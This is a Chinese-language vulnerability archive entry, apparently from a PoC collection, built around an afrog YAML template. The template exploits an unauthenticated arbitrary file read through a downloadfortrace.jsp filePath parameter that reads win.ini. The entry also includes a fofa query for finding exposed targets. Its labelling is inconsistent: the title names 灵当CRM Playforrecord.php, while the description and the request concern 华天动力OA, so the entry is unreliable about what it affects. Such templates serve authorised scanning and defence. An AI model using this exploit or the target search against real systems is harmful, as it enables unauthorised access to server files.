---
title: 'huatiandongli-oa-downloadfortrace-fileread: 灵当CRM Playforrecord.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 灵当
product: 灵当CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huatiandongli-oa-downloadfortrace-fileread.yaml
biupoc_url: https://poc.biu.life/ti/ckd8HuuvfYT-XajOQxeqh2LTc-EUuuAmscQBHmLGKj07OleAMCcjSdxSIN4h_59N1PZLkIECeVpiWDD8MvI7BmNptZjiJaIsI1733WAJZl2v-9ZLhkGsfPKTnMSpYQ9E0wAofsu8Z1jV5ogzFAS1-8bK3uwUobzDwz_o
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%81%B5%E5%BD%93CRM/%E7%81%B5%E5%BD%93CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3Playforrecord%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/51mis-modules-Accounts-Playforrecord-download-fileread.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%81%B5%E5%BD%93CRM/%E7%81%B5%E5%BD%93CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3pdf.php%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3265358.html
- https://www.wlaqsys.com/archives/12499
- https://mrxn.net/record/202505
- https://www.gm7.org/archives/32778
---

# huatiandongli-oa-downloadfortrace-fileread: 灵当CRM Playforrecord.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ckd8HuuvfYT-XajOQxeqh2LTc-EUuuAmscQBHmLGKj07OleAMCcjSdxSIN4h_59N1PZLkIECeVpiWDD8MvI7BmNptZjiJaIsI1733WAJZl2v-9ZLhkGsfPKTnMSpYQ9E0wAofsu8Z1jV5ogzFAS1-8bK3uwUobzDwz_o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：灵当CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

华天动力OA downloadfortrace.jsp接口处存在任意文件读取漏洞，未经身份认证的攻击者可利用此漏洞获取服务器内部敏感文件，使系统处于极不安全的状态。fofa: body="crmcommon/js/jquery/jquery-1.10.1.min.js" || body="http://localhost:8088/crm/index.php" && body="ldcrm.base.js" || title="灵当CRM"

## PoC

```yaml
id: huatiandongli-oa-downloadfortrace-fileread

info:
  name: 灵当CRM Playforrecord.php 任意文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    华天动力OA downloadfortrace.jsp接口处存在任意文件读取漏洞，未经身份认证的攻击者可利用此漏洞获取服务器内部敏感文件，使系统处于极不安全的状态。
    fofa: body="crmcommon/js/jquery/jquery-1.10.1.min.js" || body="http://localhost:8088/crm/index.php" && body="ldcrm.base.js" || title="灵当CRM"
  reference:
    - https://cloud.tencent.com/developer/article/2443505
  tags: huatiandongli,oa,fileread
  created: 2025/08/19

rules:
  r0:
    request:
      method: GET
      path: /OAapp/jsp/trace_eWebEditor/downloadfortrace.jsp?filePath=c:/windows/win.ini
    expression: >-
      response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")

expression: r0()
```

独立文件：[`pocs/2025/2025_huatiandongli-oa-downloadfortrace-fileread-灵当crm-playforrecord-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_huatiandongli-oa-downloadfortrace-fileread-灵当crm-playforrecord-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huatiandongli-oa-downloadfortrace-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%81%B5%E5%BD%93CRM/%E7%81%B5%E5%BD%93CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3Playforrecord%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/51mis-modules-Accounts-Playforrecord-download-fileread.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%81%B5%E5%BD%93CRM/%E7%81%B5%E5%BD%93CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3pdf.php%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3265358.html
- https://www.wlaqsys.com/archives/12499
- https://mrxn.net/record/202505
- https://www.gm7.org/archives/32778
